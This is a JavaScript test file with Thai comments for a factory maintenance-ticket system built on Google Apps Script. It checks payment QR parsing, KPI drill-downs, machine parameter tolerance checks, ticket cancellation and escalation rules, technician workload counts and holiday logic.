  assert.strictEqual(tlv(tlv(pp("012345678901234"))["29"])["03"], "012345678901234", "e-Wallet");

  // ไม่ใช่รูปแบบที่รู้จัก = ไม่ใช่พร้อมเพย์ ผู้เรียกจะได้ไปลองตีความเป็นรูปแทน
  ["", "abc", "0812345", "https://drive.google.com/file/d/xxx/view"].forEach((v) =>
    assert.strictEqual(pp(v), "", JSON.stringify(v)));

  // ใส่เบอร์ไว้ = ไม่ต้องไปหารูป สองทางนี้ต้องไม่โผล่พร้อมกัน
  gas.cfg_ = () => "0812345678";
  assert.strictEqual(gas.beerQrUrl_(), "");
}

/* ═══ QR เลี้ยงเบียร์แบบรูป — รับลิงก์แชร์ Drive ได้ ไม่ใช่เฉพาะ id เปล่า ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const qr = (v) => { gas.cfg_ = () => v; return gas.beerQrUrl_(); };

  assert.strictEqual(qr(""), "", "ไม่ได้ตั้งค่าไว้ = ไม่โชว์ช่องทางโอน");
  const id = "1AbCdEfGhIjKlMnOpQrStUvWxYz012345";
  assert.ok(qr(id).indexOf(id) > -1);
  // ลิงก์แชร์ทั้งเส้นคือสิ่งที่คนวางมาจริง ๆ — เคยทำใบแจ้งซ่อมหายมาแล้วตอนตั้ง DRIVE_FOLDER_ID
  assert.strictEqual(qr("https://drive.google.com/file/d/" + id + "/view?usp=drive_link"), qr(id));
  assert.strictEqual(qr("https://i.example.com/pay.png"), "https://i.example.com/pay.png",
                     "URL รูปจากที่อื่นต้องใช้ตรง ๆ ไม่ใช่ไปตีความเป็น id ของ Drive");
}

/* ═══ รายละเอียดใต้การ์ด KPI — ตัวเลขที่ตรวจสอบไม่ได้คือตัวเลขที่ไม่มีใครเชื่อ ═══ */
{
  /* ตั้งใจวางใบพัดลม (ที่ไม่ควรถูกนับ) ไว้ "ตัวแรก" และใบที่ทันกำหนดไว้ก่อนใบที่เลย
     ถ้าเรียงไม่ทำงาน ลำดับจะยังเป็นแบบนี้ เทสต์จึงจับได้จริง ไม่ใช่ผ่านเพราะบังเอิญ */
  const rows = [
    mk("D3", "พัดลมสำหรับคน Ext 1", "2026-01-07T08:00:00Z",
       { status: STATUS.DONE, completed_at: "2026-01-07T18:00:00Z" }),
    mk("D1", "Cut Slot2", "2026-01-05T08:00:00Z",
       { status: STATUS.DONE, completed_at: "2026-01-05T18:00:00Z", due_at: "2026-01-06T08:00:00Z" }),
    mk("D2", "Cut Slot2", "2026-01-06T08:00:00Z",
       { status: STATUS.DONE, completed_at: "2026-01-09T08:00:00Z", due_at: "2026-01-07T08:00:00Z" }),  // เลยกำหนด
  ];
  sandbox.setMachines([
    { name: "Cut Slot2", group: "เครื่องจักรหลัก" },
    { name: "พัดลมสำหรับคน Ext 1", group: "เครื่องใช้ไฟฟ้า" },
  ]);
  // drill ของ %Breakdown ตัดเวลาตามเดือน จึงต้องบอกปี/เดือน และชุดใบที่ใช้ตัด
  const p = { list: rows, pm: { workHours: 100 }, year: 2026, month: "01", all: rows };
  const k = kpiSummary(rows, 72, p.pm, 30, periodWindow(p));

  // ใบที่เลยกำหนดต้องขึ้นก่อน และถูกทำเครื่องหมายว่าผิดปกติ
  const ot = kpiDrill("onTime", k, p, 72);
  assert.strictEqual(ot.rows.length, 3);
  assert.strictEqual(ot.rows[0].cells[0], "D2", "ใบที่เลยกำหนดต้องอยู่บนสุด");
  assert.strictEqual(ot.rows[0].bad, true);
  assert.strictEqual(ot.rows[1].bad, false);

  /* %Breakdown ต้องแสดงทั้งใบที่นับและใบที่ถูกตัดทิ้งพร้อมเหตุผล
     ถ้าโชว์แต่ใบที่นับ คนจะสงสัยว่าทำไมใบที่ตัวเองปิดไปหายไป แล้วเลิกเชื่อตัวเลข */
  const bd = kpiDrill("breakdown", k, p, 72);
  assert.strictEqual(bd.rows.length, 3, "ต้องแสดงทุกใบที่ปิดแล้ว ไม่ใช่เฉพาะใบที่นับ");
  assert.strictEqual(bd.rows.filter((r) => r.bad).length, 1, "พัดลมต้องถูกทำเครื่องหมายว่าไม่นับ");
  assert.strictEqual(bd.rows[2].cells[0], "D3", "ใบที่ไม่นับต้องไปอยู่ท้ายสุด");
  assert.ok(bd.rows[2].cells[6].indexOf("ไม่นับ") > -1, bd.rows[2].cells[6]);
  // คอลัมน์เวลาต้องอยู่คู่กัน — ใบที่ไม่ได้ลงเวลาซ่อมต้องบอกตรง ๆ ไม่ใช่โชว์ 0
  assert.strictEqual(bd.head.slice(3, 6).join("|"),
    "หยุดในเดือนนี้|ทั้งใบ (คร่อมเดือน)|ช่างลงมือในเดือนนี้");
  assert.ok(bd.rows[0].cells[5].indexOf("ไม่ได้ลงเวลาซ่อม") > -1, bd.rows[0].cells[5]);
  // ใบที่ไม่คร่อมเดือนต้องขึ้น "—" ไม่ใช่เลขซ้ำกับคอลัมน์ซ้าย
  assert.strictEqual(bd.rows[0].cells[4], "—", "ใบที่อยู่ในเดือนเดียวไม่ต้องโชว์ความยาวทั้งใบ");

  /* ยอดรวมต้องอยู่ที่หัวคอลัมน์เวลา และต้องเป็นเลขเดียวกับที่การ์ดใช้
     ถ้าหัวตารางรวมทุกแถวที่แสดง จะรวมใบพัดลมเข้าไปด้วยแล้วไม่ตรงกับการ์ด */
  assert.ok(bd.sums[3].includes(fmtDuration(k.machineDowntime)), bd.sums[3]);
  assert.ok(bd.sums[5].includes(fmtDuration(k.machineWrench)), bd.sums[5]);
  assert.strictEqual(bd.sums[0], null, "คอลัมน์ที่ไม่ใช่ตัวเลขต้องไม่มียอดรวม");
  assert.strictEqual(bd.sums.length, bd.head.length, "ยอดรวมต้องเรียงตรงกับหัวคอลัมน์");
  // D1 10 ชม. + D2 72 ชม. = 82 · พัดลม 10 ชม. ต้องไม่ถูกบวกเข้าไป (ถ้าบวกจะได้ 92)
  assert.strictEqual(k.machineDowntime, 82, "ยอดรวมต้องนับเฉพาะใบของเครื่องจักรผลิต");

  // ซ่อมซ้ำนับเป็น "เครื่อง" ไม่ใช่ "ใบ" — รายการจึงต้องเป็นรายเครื่อง
  const rp = kpiDrill("repeat", k, p, 72);
  assert.strictEqual(rp.rows.length, 2, "2 เครื่อง ไม่ใช่ 3 ใบ");
  assert.strictEqual(rp.rows[0].cells[0], "Cut Slot2");
  assert.strictEqual(rp.rows[0].bad, true, "แจ้ง 2 ครั้ง = นับเป็นซ่อมซ้ำ");
  assert.strictEqual(rp.rows[1].bad, false);

  /* กดที่เครื่องแล้วต้องเข้าไปเห็นใบของเครื่องนั้น — ตัวเลข "แจ้ง 2 ครั้ง" อย่างเดียว
     ยังแยกไม่ออกว่าเป็นอาการเดียวกันซ้ำ (ซ่อมไม่หาย) หรือคนละเรื่องกัน (เครื่องเก่า) */
  assert.strictEqual(rp.rows[0].into, "Cut Slot2", "แถวรายเครื่องต้องกดเข้าไปต่อได้");
  const inner = kpiDrill("repeatMachine", k, p, 72, "Cut Slot2");
  assert.strictEqual(inner.rows.length, 2);
  assert.strictEqual(inner.back, true, "ชั้นในต้องมีปุ่มย้อนกลับ");
  assert.strictEqual(inner.rows[0].cells[0].indexOf("5/1/") > -1, true, "เรียงเก่า→ใหม่ ไม่ใช่ใหม่→เก่า");
  assert.ok(inner.rows[0].cells[4].indexOf("ครั้งแรก") > -1, inner.rows[0].cells[4]);
  assert.ok(inner.rows[1].cells[4].indexOf("1 วัน") > -1, inner.rows[1].cells[4]);
  assert.strictEqual(inner.rows[1].id, "D2", "กดแถวแล้วต้องเปิดใบนั้นได้");
  // เครื่องที่ไม่มีใบเลยต้องได้ตารางว่าง ไม่ใช่พัง
  assert.strictEqual(kpiDrill("repeatMachine", k, p, 72, "ไม่มีเครื่องนี้").rows.length, 0);

  assert.strictEqual(kpiDrill("ไม่มีชุดนี้", k, p, 72), null);
  sandbox.setMachines([]);
}

/* ═══ พารามิเตอร์เครื่องจักร — ทรง kv ของโปรเจคระบบบันทึกพารามิเตอร์ ═══
   ต้นทางยังไม่ได้ deploy จริง ชุดนี้จึงจำลองชีต Machines + Logs ตามรูปแบบที่ตกลงกันไว้
   สิ่งที่ต้องกันไว้ให้แน่นคือ "ตัดสินผ่าน/ไม่ผ่านเหมือนต้นทางเป๊ะ" — ถ้าเพี้ยน
   สองระบบจะบอกคนละอย่างกับค่าเดียวกัน ซึ่งแย่กว่าไม่มีหน้านี้เลย */
/* วัตถุที่สร้างในแซนด์บ็อกซ์ของ vm คนละ prototype กับฝั่งเทสต์ deepStrictEqual จึงไม่ผ่านทั้งที่ค่าตรงกัน */
const J = (v) => JSON.stringify(v);

function paramGas() {
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = { formatDate: (d) => {
    const q = (n) => String(n).padStart(2, "0");
    return `${d.getFullYear()}-${q(d.getMonth() + 1)}-${q(d.getDate())}`;
  } };
  gas.prop_ = () => "PARAM_FILE";
  gas.cfg_ = (k, d) => d;
  gas.requireAuth_ = () => ({ name: "ช่างชล", role: "LEAD" });
  gas.writeAudit_ = () => {};
  gas.machines_ = () => [
    { name: "Extrusion 2 - 92", code: "SM-B4-EX-02", aliases: ["Ext2-92"] },
    { name: "UV 2", code: "SM-B3-UV-02", aliases: ["UV2"] },
  ];

  const MACHINES = [
    ["machineId", "name", "fields", "std", "tol", "remark", "form"],
    ["EXT2-92", "Extrusion 92-188",
     "#ข้อมูลงานที่ผลิต;product:Product / รหัสสินค้า:text;thickness:ความหนา:text;" +
     "#อุณหภูมิ Extruder;z1:ZONE 1 (°C):num;z2:ZONE 2 (°C):num;z3:ZONE 3 (°C):num;" +
     "#พารามิเตอร์เทคนิค;speed:SPEED (รอบสกรู):num;amp:AMP. (กระแสมอเตอร์):num",
     "z1=180;z2=180;z3=180;speed=45", "z1=10;speed=2;*=5", "บวก-ลบ ไม่เกิน 10 องศา", "FM-MT-11 Rev.00"],
    ["UV2", "UV 2 (SM-B4-UV-02)", "#ความเข้มแสง;uv1:หลอดที่ 1 (mj/cm²):num", "uv1=160", "20", "", "FM-MT-13 Rev.00"],
    ["TF1", "Transfer 1", "#ทั่วไป;t1:อุณหภูมิ (°C):num", "", "", "", "FM-MT-22 Rev.00"],
  ];
  const LOGS = [
    ["date", "round", "machine", "operator", "status", "data", "remark", "savedAt"],
    ["2026-09-28", "7.00", "EXT2-92", "ช่างสมชาย", "เดินเครื่องผลิต", "product=Modern Beige;z1=181;z2=182;z3=180;speed=45;amp=81", "", ""],
    ["2026-09-29", "7.00", "UV2", "ช่างอนุชา", "หยุดเครื่อง", "uv1=0", "ซ่อมสายพาน", ""],
    ["2026-09-29", "16.00", "EXT2-92", "ช่างวิรัตน์", "เดินเครื่องผลิต", "product=Modern Beige;z1=201;z2=201;z3=183.5;speed=45.5;amp=81", "", ""],
  ];
  const mk = (rows) => ({
    getLastRow: () => rows.length,
    getLastColumn: () => rows[0].length,
    getName: () => "sheet",
    getDataRange: () => ({ getValues: () => rows.map((r) => r.slice()) }),
    getRange: (a, b, c, d) => ({ getValues: () => [rows[0].slice()] }),
  });
  gas.paramSS_ = () => ({
    getName: () => "ไฟล์พารามิเตอร์",
    getSheetByName: (n) => (n === "Machines" ? mk(MACHINES) : null),
    getSheets: () => [mk(MACHINES), Object.assign(mk(LOGS), { getName: () => "Logs" })],
  });
  gas.paramLogSheet_ = () => Object.assign(mk(LOGS), { getName: () => "Logs" });
  return gas;
}

{
  const gas = paramGas();

  // ── ตัวแยกข้อความ ยกมาจากต้นทาง ต้องให้ผลเหมือนกันทุกกรณี ──
  assert.strictEqual(J(gas.kvParse_("z1=196;m1=60")), J({ z1: "196", m1: "60" }));
  assert.strictEqual(J(gas.kvParse_("")), "{}", "เซลล์ว่างต้องไม่พัง");
  assert.strictEqual(J(gas.kvParse_("=5;x=")), J({ x: "" }), "key ว่างต้องถูกทิ้ง ค่าว่างต้องเก็บไว้");

  const tol = gas.kvTol_("z1=10;speed=2;*=5");
  assert.strictEqual(gas.kvTolFor_(tol, "z1"), 10);
  assert.strictEqual(gas.kvTolFor_(tol, "speed"), 2);
  // ฟิลด์ในเครื่องเดียวกันคนละหน่วย ±10 ที่ถูกกับ °C ไร้ความหมายกับ % จึงต้องมีค่าตั้งต้น
  assert.strictEqual(gas.kvTolFor_(tol, "อะไรก็ไม่รู้"), 5);
  assert.strictEqual(gas.kvTolFor_(gas.kvTol_("10"), "z1"), 10, "ตัวเลขเดียวใช้ทั้งเครื่อง");
  assert.strictEqual(gas.kvTolFor_(gas.kvTol_(""), "z1"), 0);

  const g = gas.kvFields_("#กลุ่มแรก;z1:ZONE 1:num;#กลุ่มสอง;sw:สวิตช์:onoff;bare");
  assert.strictEqual(g.length, 2);
  assert.strictEqual(J(g[0].fields[0]), J({ key: "z1", label: "ZONE 1", type: "num" }));
  assert.strictEqual(g[1].fields[1].label, "bare", "ไม่ใส่ป้ายกำกับให้ใช้ key เป็นป้าย");
  assert.strictEqual(g[1].fields[1].type, "num", "ไม่ระบุชนิดถือว่าเป็นตัวเลข");

  // ── ตัดสินผ่าน/ไม่ผ่าน ──
  const std = { z1: "180", z2: "180", z3: "180", speed: "45" };
  const bad = gas.kvCheck_({ z1: "201", z2: "186", z3: "183.5", speed: "45.5", amp: "999" }, std, tol);
  // z1 ห่าง 21 เกิน 10 · z2 ไม่ได้ระบุเกณฑ์จึงใช้ค่าตั้งต้น 5 ห่าง 6 ก็หลุดเหมือนกัน
  assert.strictEqual(J(bad.map((x) => x.key).sort()), J(["z1", "z2"]));
  // amp ไม่มีค่ามาตรฐาน = เก็บค่าไว้เฉย ๆ ไม่ใช่ "ผ่าน" และต้องไม่ถูกเตือน
  assert.ok(!bad.some((x) => x.key === "amp"));
  // ค่าว่าง = ไม่ได้วัด ไม่ใช่ 0 ถ้านับเป็น 0 ทุกช่องที่ยังไม่กรอกจะกลายเป็นของหลุดมาตรฐาน
  assert.strictEqual(gas.kvCheck_({ z1: "" }, { z1: "180" }, tol).length, 0);
}

{
  const gas = paramGas();
  const st = gas.apiParamStatus("t");
  const by = {};
  st.machines.forEach((m) => { by[m.id] = m; });

  assert.strictEqual(st.round, "16.00", "รอบปัจจุบันคือรอบของแถวที่บันทึกล่าสุด");
  assert.strictEqual(st.asOf, "2026-09-29");

  assert.strictEqual(by["EXT2-92"].state, "bad");
  assert.strictEqual(J(by["EXT2-92"].alerts.map((a) => a.label)), J(["ZONE 1 (°C)", "ZONE 2 (°C)"]),
    "ต้องได้ชื่อไทยจากชีต Machines ไม่ใช่ key ดิบอย่าง z1");
  assert.strictEqual(by["EXT2-92"].stale, false);
  assert.strictEqual(by["EXT2-92"].watched, 4);
  assert.strictEqual(by["EXT2-92"].total, 7);
  assert.strictEqual(by["EXT2-92"].form, "FM-MT-11 Rev.00", "รหัสฟอร์มต้องมาจากชีต ห้าม hardcode");

  // หยุดเครื่องมาก่อนค่าหลุด — เครื่องที่ดับอยู่ ค่า 0 ทุกตัวไม่ใช่ความผิดปกติ
  assert.strictEqual(by["UV2"].state, "stop");
  assert.strictEqual(by["UV2"].stale, true, "บันทึกรอบ 7.00 ตอนที่รอบปัจจุบันคือ 16.00");

  // เครื่องที่ยังไม่มีใครบันทึกต้องขึ้นการ์ดด้วย ไม่ใช่หายไปเงียบ ๆ
  assert.strictEqual(by["TF1"].state, "none");
  assert.strictEqual(by["TF1"].watched, 0);

  // ── ผูกกับทะเบียนเครื่องจักรของ CMMS ──
  assert.strictEqual(by["EXT2-92"].cmms, "Extrusion 2 - 92", "ชื่อเดิม Ext2-92 ในทะเบียนต้องจับได้");
  assert.strictEqual(by["TF1"].cmms, "", "ไม่มีในทะเบียน = ต้องว่าง ไม่ใช่เดาชื่อใกล้เคียง");
}

{
  const gas = paramGas();
  const d = gas.apiParamMachine("t", "EXT2-92");
  assert.strictEqual(d.operator, "ช่างวิรัตน์");
  assert.strictEqual(d.groups.length, 3, "ต้องแบ่งกลุ่มตาม #ชื่อกลุ่ม");

  const f = {};
  d.groups.forEach((g) => g.fields.forEach((x) => { f[x.key] = x; }));
  assert.strictEqual(f.z1.result, "หลุด");
  assert.strictEqual(f.z1.diff, 21);
  assert.strictEqual(f.z3.result, "ผ่าน");
  assert.strictEqual(f.amp.result, "ไม่ได้เฝ้า", "ไม่มีค่ามาตรฐาน = ไม่ได้เฝ้า ไม่ใช่ผ่าน");
  assert.strictEqual(f.amp.std, "");
  assert.strictEqual(f.product.value, "Modern Beige", "ข้อมูลงานที่ผลิตต้องแสดงด้วย ใช้สืบย้อนของเสีย");

  // ประวัติเรียงใหม่->เก่า และนับค่าที่หลุดของแต่ละรอบ
  assert.strictEqual(J(d.history.map((h) => h.round)), J(["16.00", "7.00"]));
  assert.strictEqual(J(d.history.map((h) => h.bad)), J([2, 0]));
}

{
  const gas = paramGas();
  const made = [];
  gas.apiCreateTicket = (p) => { made.push(p); return { ticket_id: "MT-0999/2569" }; };

  const res = gas.apiParamMakeTicket("t", "EXT2-92", { priority: "วิกฤต" });
  assert.strictEqual(res.ticket_id, "MT-0999/2569");
  const t = made[0];
  assert.strictEqual(t.machine_name, "Extrusion 2 - 92", "ต้องใช้ชื่อในทะเบียน ไม่ใช่ EXT2-92");
  assert.ok(t.description.indexOf("ZONE 1 (°C) = 201") > -1, "ต้องเติมค่าที่หลุดให้เอง");
  assert.ok(t.description.indexOf("มาตรฐาน 180") > -1);
  assert.ok(t.description.indexOf("ZONE 3") === -1, "ค่าที่ผ่านต้องไม่ไปอยู่ในใบ");
  // ISO: ใบต้องตามกลับไปหาบันทึกต้นทางได้ — ผู้บันทึก เวลา และรหัสแบบฟอร์ม
  assert.ok(t.cause.indexOf("ช่างวิรัตน์") > -1 && t.cause.indexOf("16.00") > -1 &&
            t.cause.indexOf("FM-MT-11 Rev.00") > -1, t.cause);
  assert.strictEqual(t.priority, "วิกฤต");

  // เครื่องที่ยังไม่ผูกทะเบียนต้องปฏิเสธพร้อมบอกวิธีแก้ ไม่ใช่ออกใบที่ผูกเครื่องผิด
  assert.throws(() => gas.apiParamMakeTicket("t", "TF1", {}), /ชื่อเดิมที่เคยใช้/);
  /* เครื่องที่บันทึกว่าหยุดเครื่องอ่านค่าได้ 0 ซึ่งหลุดมาตรฐานทุกตัวตามสูตร
     แต่เป็นเครื่องที่ดับอยู่ ไม่ใช่เครื่องที่พัง ต้องไม่ออกใบให้ ไม่งั้นสถิติงานเสียเพี้ยน */
  assert.throws(() => gas.apiParamMakeTicket("t", "UV2", {}), /หยุดเครื่อง/);
}

{
  // ── ตารางกับกราฟเดิมต้องอ่านทรง kv ได้ด้วย ไม่ใช่มีแต่หน้าสถานะที่ใช้ได้ ──
  const gas = paramGas();
  gas.canonical_ = (v) => ({ "EXT2-92": "Extrusion 2 - 92", "UV2": "UV 2", "TF1": "TF1" }[String(v).trim()] || String(v).trim());
  const out = gas.apiParamData("t", "", "", "");
  assert.strictEqual(out.layout, "kv");
  const z1 = out.rows.filter((r) => r.param === "ZONE 1 (°C)");
  assert.strictEqual(z1.length, 2, "ต้องกางเซลล์ data ออกเป็นแถวละค่า");
  assert.strictEqual(z1[1].value, 201);
  assert.strictEqual(z1[1].status, "สูงกว่าพิกัด", "พิกัดต้องคิดจาก std ± เกณฑ์ ของต้นทาง");
  assert.strictEqual(z1[0].status, "ปกติ");
  // ค่าที่เป็นข้อความ (Product) ไม่ใช่ตัวเลข ต้องไม่ไปโผล่ในกราฟแนวโน้ม
  assert.ok(!out.rows.some((r) => r.param.indexOf("Product") > -1));
}


/* ═══ ถังขยะ — ใบที่ยกเลิกต้องหลุดออกจากทุกตัวเลข ═══ */
{
  const base = [
    mk("C1", "Cut Slot2", "2026-02-01T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-02-01T10:00:00Z", cost: 900 }),
    mk("C2", "Cut Slot2", "2026-02-02T08:00:00Z", { status: STATUS.CANCEL, cost: 5000, cancel_reason: "แจ้งซ้ำ" }),
  ];
  assert.strictEqual(live(base).length, 1, "ใบที่ยกเลิกต้องหายจากชุดข้อมูลที่ใช้คำนวณ");
  assert.strictEqual(isDead(base[1]), true);
  assert.strictEqual(isDead(base[0]), false);
  // ค่าใช้จ่ายของใบที่ยกเลิกต้องไม่ไปโผล่ในสถิติรายเครื่อง
  assert.strictEqual(machineStats(live(base), []).find((x) => x.machine === "Cut Slot2").cost, 900);
}

/* ═══ กระดานภาระงานช่าง ═══ */
{
  const now = new Date();
  const yday = new Date(now.getTime() - 864e5).toISOString();
  sandbox.setTickets([
    { ticket_id: "W1", machine_name: "A", assignee: "ช่างชล", status: STATUS.WAIT, priority: "วิกฤต", due_at: yday },
    { ticket_id: "W2", machine_name: "B", assignee: "ช่างชล, ช่างตั้ม", status: STATUS.REPAIR, priority: "ปกติ" },
    { ticket_id: "W3", machine_name: "C", assignee: "ช่างตั้ม", status: STATUS.CANCEL, priority: "ด่วน" },
    { ticket_id: "W4", machine_name: "D", assignee: "",        status: STATUS.WAIT, priority: "ปกติ" },
    { ticket_id: "W5", machine_name: "E", assignee: "ช่างชล", technician: "ช่างเบิร์ด", status: STATUS.DONE,
      created_at: "2026-02-01T08:00:00Z", started_at: "2026-02-01T08:00:00Z", completed_at: "2026-02-01T10:00:00Z" },
  ]);
  const rows = workloadRows({ list: [] });      // ช่วงเวลาว่าง = วัดเฉพาะงานค้าง ณ ตอนนี้
  const chon = rows.find((r) => r.name === "ช่างชล");
  const tum  = rows.find((r) => r.name === "ช่างตั้ม");

  assert.strictEqual(chon.open, 2, "ช่างชลถือ W1 กับ W2");
  assert.strictEqual(tum.open, 1, "ใบที่ยกเลิกต้องไม่นับเป็นภาระงาน");
  assert.strictEqual(chon.urgent, 1, "นับเฉพาะวิกฤต+ด่วน");
  assert.strictEqual(chon.late, 1, "W1 เลยกำหนดมาเมื่อวาน");
  assert.ok(!rows.some((r) => r.name === ""), "ใบที่ยังไม่มอบหมายต้องไม่กลายเป็นคนชื่อว่าง");
  // ใบเดียวมอบหมาย 2 คน ต้องนับให้ทั้งคู่
  assert.ok(chon.byStatus[STATUS.REPAIR] === 1 && tum.byStatus[STATUS.REPAIR] === 1);

  /* เครดิตงานที่ปิดแล้วต้องไปที่ "ผู้เข้าซ่อม" ไม่ใช่คนที่ถูกมอบหมายไว้แต่แรก
     และเวลาที่แสดงต้องเป็นเวลาที่ช่างลงมือจริง — ใบที่ค้างรออะไหล่ 5 วันไม่ใช่ภาระของช่าง */
  const closed = workloadRows({ list: [{ ticket_id: "W5", assignee: "ช่างชล", technician: "ช่างเบิร์ด",
    status: STATUS.DONE, created_at: "2026-02-01T08:00:00Z",
    started_at: "2026-02-01T09:00:00Z", completed_at: "2026-02-01T10:00:00Z" }] });
  assert.strictEqual(closed.find((r) => r.name === "ช่างเบิร์ด").closed, 1);
  assert.strictEqual(closed.find((r) => r.name === "ช่างเบิร์ด").mttr, 1,
    "ลงมือ 09:00-10:00 = 1 ชม. ไม่ใช่ 2 ชม. ที่นับรวมชั่วโมงที่ใบรอคิวอยู่");

  // ไม่เคยกดปุ่ม "เริ่มซ่อม" = ไม่รู้ว่าลงมือนานแค่ไหน ต้องเว้นว่าง ไม่ใช่เดาจากเวลาที่ใบค้าง
  const noStart = workloadRows({ list: [{ ticket_id: "W6", technician: "ช่างเบิร์ด",
    status: STATUS.DONE, created_at: "2026-02-01T08:00:00Z", completed_at: "2026-02-05T10:00:00Z" }] });
  assert.strictEqual(noStart.find((r) => r.name === "ช่างเบิร์ด").mttr, null);
  assert.ok(!closed.find((r) => r.name === "ช่างชล")?.closed, "คนที่ถูกมอบหมายแต่ไม่ได้ลงมือ ไม่ได้เครดิต");
  sandbox.setTickets([]);
}

/* ═══ วันหยุดในปฏิทิน ═══ */
{
  sandbox.setPmCal({ holidays: { "2026-04-13": { name: "วันสงกรานต์" } }, workSaturday: false });
  assert.strictEqual(dayOffKind("2026-04-13"), "holiday");
  assert.strictEqual(dayOffKind("2026-09-20"), "weekend", "20 ก.ย. 2026 เป็นวันอาทิตย์");
  assert.strictEqual(dayOffKind("2026-09-19"), "weekend", "19 ก.ย. 2026 เป็นวันเสาร์");
  assert.strictEqual(dayOffKind("2026-09-23"), "", "วันพุธเป็นวันทำงาน");

  // โรงงานที่ทำงานวันเสาร์ ต้องไม่ถูกมองว่าเสาร์เป็นวันหยุด แต่อาทิตย์ยังหยุดอยู่
  sandbox.setPmCal({ holidays: {}, workSaturday: true });
  assert.strictEqual(dayOffKind("2026-09-19"), "", "ทำงานวันเสาร์");
  assert.strictEqual(dayOffKind("2026-09-20"), "weekend");
  sandbox.setPmCal(null);
  assert.strictEqual(dayOffKind("2026-09-23"), "", "ยังไม่โหลดปฏิทินต้องไม่พัง");
}

/* ═══ ยกระดับเมื่อเลยกำหนดไปไกล ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.cfg_ = (k, d) => d;                     // SLA ตามค่าตั้งต้น: วิกฤต 4 · ปกติ 72

  const now = Date.parse("2026-09-23T12:00:00Z");
  const hrs = (h) => new Date(now - h * 36e5).toISOString();

  const rows = [
    // วิกฤต SLA 4 ชม. → กำหนดเสร็จที่ 4 ชม. · เกณฑ์ 2 เท่า = แจ้งเมื่อผ่าน 8 ชม.
    { ticket_id: "E1", priority: "วิกฤต", status: "รอซ่อม", created_at: hrs(9),  due_at: "" },
    { ticket_id: "E2", priority: "วิกฤต", status: "รอซ่อม", created_at: hrs(7),  due_at: "" },
    // ปกติ SLA 72 ชม. → แจ้งเมื่อผ่าน 144 ชม. · 100 ชม. ยังไม่ถึง
    { ticket_id: "E3", priority: "ปกติ",  status: "กำลังซ่อม", created_at: hrs(100), due_at: "" },
    { ticket_id: "E4", priority: "ปกติ",  status: "กำลังซ่อม", created_at: hrs(200), due_at: "" },
    { ticket_id: "E5", priority: "วิกฤต", status: "ซ่อมเสร็จสมบูรณ์", created_at: hrs(500), due_at: "" },
    { ticket_id: "E6", priority: "วิกฤต", status: "ยกเลิก",   created_at: hrs(500), due_at: "" },
    { ticket_id: "E7", priority: "วิกฤต", status: "รอซ่อม",   created_at: "",       due_at: "" },
  ];

  const ids = gas.escalateRows_(rows, now, 2).map((t) => t.ticket_id).join("|");
  assert.strictEqual(ids, "E1|E4", "เฉพาะใบที่เลยกำหนดเกิน 2 เท่าของ SLA ของระดับตัวเอง");

  /* หัวใจของเกณฑ์นี้ — งานปกติที่เลยมา 100 ชม. ยังไม่ถูกแจ้ง
     แต่งานวิกฤตที่เลยมาแค่ 5 ชม. ถูกแจ้งแล้ว ถ้าใช้ชั่วโมงคงที่จะกลับด้านกันทันที */
  assert.ok(!ids.includes("E3"));

  // หัวหน้าเลื่อนกำหนดให้ใหม่ ต้องนับจากกำหนดใหม่ ไม่ใช่ย้อนไปนับจากวันแจ้ง
  const moved = [{ ticket_id: "M1", priority: "วิกฤต", status: "รอซ่อม",
    created_at: hrs(100), due_at: new Date(now + 36e5).toISOString() }];
  assert.strictEqual(gas.escalateRows_(moved, now, 2).length, 0, "เลื่อนกำหนดแล้วต้องไม่ถูกแจ้ง");

  // ปรับเกณฑ์ให้เข้มขึ้นแล้วต้องแจ้งน้อยลง
  assert.ok(gas.escalateRows_(rows, now, 5).length < gas.escalateRows_(rows, now, 2).length);
}

/* ═══ ยกเลิกใบ — ด่านฝั่ง server ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };

  let asked = null;
  gas.requireAuth_ = (tok, role) => { if (role) asked = role; return { name: "หัวหน้าเอ", role: "LEAD" }; };
  let got = null;
  gas.updateTicketInternal_ = (id, ch) => { got = ch; return { ok: true }; };

  // ไม่ใส่เหตุผล = ไม่ให้ผ่าน
  assert.throws(() => gas.apiUpdateTicket("tok", "T1", { status: "ยกเลิก" }), /เหตุผล/);
  assert.throws(() => gas.apiUpdateTicket("tok", "T1", { status: "ยกเลิก", cancel_reason: "   " }), /เหตุผล/);

  asked = null;
  gas.apiUpdateTicket("tok", "T1", { status: "ยกเลิก", cancel_reason: "แจ้งซ้ำ" });
  assert.strictEqual(asked, "LEAD", "ยกเลิกต้องขอสิทธิ์หัวหน้างาน");
  assert.strictEqual(got.cancel_reason, "แจ้งซ้ำ");

  // ยกเลิกทีละหลายใบไม่ได้ เพราะเหตุผลต้องเป็นรายใบ
  assert.throws(() => gas.apiBulkUpdate("tok", ["T1"], { status: "ยกเลิก" }), /รายใบ/);
}

/* ═══ ตาราง PM รับงานวางแผนทุกชนิด ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.canonical_ = (v) => String(v || "");
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = {
    formatDate: (d) => {
      const p = (n) => String(n).padStart(2, "0");
      return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`;
    },
    formatString: (f, y, m) => `${y}-${String(m).padStart(2, "0")}`,
  };

  const H = gas.PMCAL_HEAD;
  const at = (name) => H.indexOf(name);
  const mkRow = (o) => H.map((h) => (h in o ? o[h] : ""));

  // แถวใหม่ที่มีครบสองช่อง
  const full = mkRow({ "รหัส": "PM-1", "เครื่องจักร": "Cut", "งาน PM": "ล้างฟิลเตอร์",
    "วันที่วางแผน": new Date("2026-09-10T00:00:00"), "สถานะ": "วางแผนไว้",
    "ประเภทงาน": "ปรับปรุง", "ชั่วโมงที่วางแผน": 8 });
  const o1 = gas.pmObj_(full, gas.pmIdx_(H));
  assert.strictEqual(o1.kind, "ปรับปรุง");
